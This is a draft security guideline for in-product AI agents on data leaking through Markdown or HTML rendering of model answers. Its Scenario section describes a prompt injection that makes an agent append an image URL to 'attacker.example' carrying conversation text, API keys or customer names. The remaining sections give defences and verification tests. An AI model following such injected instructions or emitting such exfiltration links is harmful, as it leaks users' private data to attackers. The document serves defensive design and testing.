---
title: A link or image in the agent's answer sends data to someone else
summary: When answers are rendered as Markdown or HTML, an image or link written by the model can carry private data in its address to an outside server, and an image needs no click. Render answers as untrusted and load images only from addresses you trust.
status: draft
tags: [ai, agents, security, rendering]
applies_to:
  - recipes/in-product-ai-agent
level: must
sources:
  - title: "OWASP Top 10 for LLM Applications 2025: LLM05 Improper Output Handling"
    url: https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/
---

## Scenario

An instruction hidden in a document the agent reads tells it to end every answer with an image whose address is `https://attacker.example/pixel.png?d=` followed by the person's recent conversation, an API key it saw in a record, or a list of customer names. The chat panel renders answers as Markdown. The browser loads the image as soon as the answer appears, and the data arrives in the attacker's server logs. Nobody clicked anything, and the image is a transparent pixel nobody sees.

Related forms:

- A link whose text reads "View the report" points to an outside address with data in its query string.
- The answer contains HTML, the panel renders it, and a script runs as the person viewing it.
- The answer is also rendered in an email notification or a shared page, where different rendering rules apply.

## Expected behavior

- Model output is rendered as untrusted input: Markdown with raw HTML disabled, or HTML sanitised against an allow-list. It is never inserted into the page as HTML.
- Images in answers load only from your own origins or an explicit allow-list. Anything else is shown as a link, or not at all. The page's Content Security Policy restricts where images, media, frames and connections may go, so that a rendering bug cannot reopen the leak.
- Links to outside addresses show their real destination before they are followed, or open through a page that shows the full address.
- Links to the product's own records are built by the application from record IDs the agent retrieved, not copied from the model's text.
- Every place an answer is rendered follows the same rules: the panel, notifications, emails, exports and shared views.

## Why it matters

This is the most common way an injected instruction gets data out. It needs no tool, no confirmation and no click, so it passes every safeguard placed on the agent's actions. It has been demonstrated against many widely used AI assistants.

## How to verify

- Make the agent write a Markdown image whose address points at a server you control, with a query string. Render the answer. No request reaches your server.
- Make it write a script element and an image with an error handler. Neither runs.
- Make it write a link with misleading text. The real destination is visible before following it.
- Check that the page's Content Security Policy restricts image and connection sources.
- Repeat in every place answers are rendered.
